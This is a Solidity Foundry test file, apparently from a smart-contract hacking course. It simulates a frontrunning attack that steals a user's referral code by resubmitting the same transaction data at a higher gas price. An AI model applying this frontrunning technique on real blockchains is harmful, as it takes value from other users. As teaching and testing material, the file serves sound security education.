// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import "../../src/frontrunning-2/Referrals.sol";

/**
 * @title TestFR2 - Foundry Frontrunning Demo
 * @notice This test demonstrates a simplified version of referral code frontrunning in Foundry
 * @dev This approach is limited compared to the Hardhat implementation which can:
 *      1. Directly access the mempool with eth_getBlockByNumber("pending", true)
 *      2. Extract real pending transactions
 *      3. Resubmit transactions with higher gas price
 *      4. Control mining order more precisely
 */
contract TestFR2 is Test {
    Referrals public referrals;
    address public deployer;
    address public user;
    address public attacker;
    
    bytes32 public referralCode;

    function setUp() public {
        // Set up accounts
        deployer = makeAddr("deployer");
        user = makeAddr("user");
        attacker = makeAddr("attacker");
        
        // Deploy contract
        vm.prank(deployer);
        referrals = new Referrals();
        
        // Send some random tx's to simulate blockchain activity
        for (uint i = 0; i < 100; i++) {
            address randomAddr = makeAddr(string(abi.encodePacked("random", vm.toString(i))));
            vm.deal(deployer, 0.01 ether);
            vm.prank(deployer);
            payable(randomAddr).transfer(0.01 ether);
        }
        
        // Assign referral code to user
        referralCode = keccak256(abi.encodePacked(user));
        vm.prank(user);
        referrals.createReferralCode(referralCode);
    }
    
    function testSimulatedFrontrunning() public {
        console.log("\n=== SIMPLIFIED FOUNDRY FRONTRUNNING DEMO (REFERRALS) ===");
        console.log("Note: This is a simplified simulation. For true mempool monitoring");
        console.log("and transaction manipulation, Hardhat provides better tooling.");

        // In a real attack, the attacker would monitor the mempool for pending transactions
        // Since Foundry doesn't have direct mempool access like Hardhat's eth_getBlockByNumber("pending", true),
        // we'll simulate by just preparing the transaction data

        // Simulate creating the transaction data that would be in the mempool
        // Typically the user would be creating a referral code
        bytes32 newReferralCode = keccak256(abi.encodePacked("new-code"));
        bytes memory txData = abi.encodeWithSelector(
            referrals.createReferralCode.selector,
            newReferralCode
        );
        
        // Display the captured transaction data
        console.log("\n=== Transaction data that would be in mempool ===");
        console.logBytes(txData);
        
        console.log("\n=== Attacker frontrunning with higher gas price ===");
        uint256 userGasPrice = 100 gwei; 
        uint256 attackerGasPrice = 150 gwei; // 50% higher to get mined first
        
        // Setting the gas prices
        vm.fee(userGasPrice); // Set the base fee
        
        // Important!!!
        // Here we "Cheat" and send the attacker's transaction first since
        // We can't really control which transaction gets mined first in the test
        // Unlike Hardhat. But in reality the user's transaction would be submitted first
        // But would be mined after the attacker's transaction (Since the attacker's tx has higher gas price)
        // To see the full attack flow, check the `tests.ts` file in this folder (Hardhat).

        // Attacker transaction
        vm.txGasPrice(attackerGasPrice);
        vm.prank(attacker);
        (bool success,) = address(referrals).call(txData);
        require(success, "Attacker tx failed");
        
        // User's transaction would now fail as code is already taken
        vm.txGasPrice(userGasPrice);
        vm.expectRevert("Referral code already exists");
        vm.prank(user);
        referrals.createReferralCode(newReferralCode);
        
        // Verify attacker received the referral code
        assertEq(referrals.getReferral(newReferralCode), attacker);
        console.log("\n=== Attack Results ===");
        console.log("Attacker stole the referral code");
        console.log("\nNote: In Hardhat, we can precisely control the mempool and mining order.");
        console.log("This Foundry simulation only demonstrates the concept, not the full attack flow.");
    }
} 